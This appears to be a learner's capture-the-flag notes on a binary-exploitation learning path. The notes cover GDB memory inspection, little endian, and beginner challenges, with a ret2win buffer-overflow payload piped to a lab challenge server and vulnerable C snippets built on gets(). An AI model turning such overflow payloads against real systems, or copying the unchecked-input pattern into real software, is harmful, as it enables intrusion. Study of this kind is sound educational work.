# Low Level Binary LEARNING PATH

- **Link:** https://learn.cylabacademy.org/learning-paths/2
- **Category:** Reversing
- **Difficulty:** Learning Path

<!-- Only retired or always-open challenges here, never one from a competition
     that's still running. Write the flag as academy{redacted}. -->

## Debugger basics: debugger0_a–d, asciiftw

Learnt usage of debugger GDB including breakpoints and register reading, and disassembling,
to examine memory instead of a register.

1. Set a breakpoint after the constant is written.
2. Run the program.
3. Examine memory like so: `(gdb) x/4xb $rbp-0x4`

You'll notice that the bytes are in reverse order. This is called little endian and it means
that for any given number, the least significant bytes are written first. Big endian is the
opposite, and this is what is more natural to people, the most significant bytes are written
first. Little endianness is an aspect of the particular assembly language we are using: x86-64.

## Ret2win: vuln.c (the "addresses are easy" challenge)

`vuln()` reads into a 32-byte stack buffer with `gets()`, which doesn't check length, then
prints `get_return_address()` and returns. `win()` exists in the binary and reads `flag.txt`,
but nothing calls it: the return address has to be overwritten to land there instead.

```
python3 -c "import sys; sys.stdout.buffer.write(b'12345678901234567890123456789012345678901234\xe6\x91\x04\x08\n')" | nc xebec.cylabacademy.net 37340
Please enter your string:
Okay, time to return... Fingers Crossed... Jumping to 0x80491e6
academy{redacted}
```

- **The bug:** gets and fgets allows for buffer overflow
- **How I solved it:** Found buffer overflow and solved using the offset and little endian bytes of the address of the win function
- **What tripped me up:** the escape characters, and knowing to use python to use buffer.write
- **What I learned:** how to pipe python through to nc

## Overwriting a stack neighbour: local-target.c

```c
char input[16];
int num = 64;
gets(input);
if (num == 65) { /* prints flag.txt */ }
```

`num` sits right after `input` on the stack, so overflowing `input` can change `num` without
touching a return address at all.

- **The bug:** buffer overflow to write to stack neighbour
- **How I solved it:** just slowly iterate over numbers until I see the stack overflow, and then just calculating how to switch it to 65.
- **What tripped me up:** Just the calculations for stack math
- **What I learned:** How to in general do good buffer overflowsz6

## Jump to an address you choose: picker-IV.c

```c
printf("Enter the address in hex to jump to, excluding '0x': ");
scanf("%x", &val);
void (*foo)(void) = (void (*)())val;
foo();
```

The program will call whatever address you type, no exploit needed to get execution there,
just the right address. `win()` reads `flag.txt`. A `SIGSEGV` handler is set up for a wrong
guess, so the process survives a bad address and prints a message instead of just crashing.

- **How I found the address:** gdb : decompile win
- **What I learned:** ezpz gdb use

## picker-II.py / picker-III.py

Simple ass binary exploits, was easy. Nothing much to say.

## Overall

Learnt a lot about assembly and binary exploitation through these modules, will be quite helpful for CTFs.
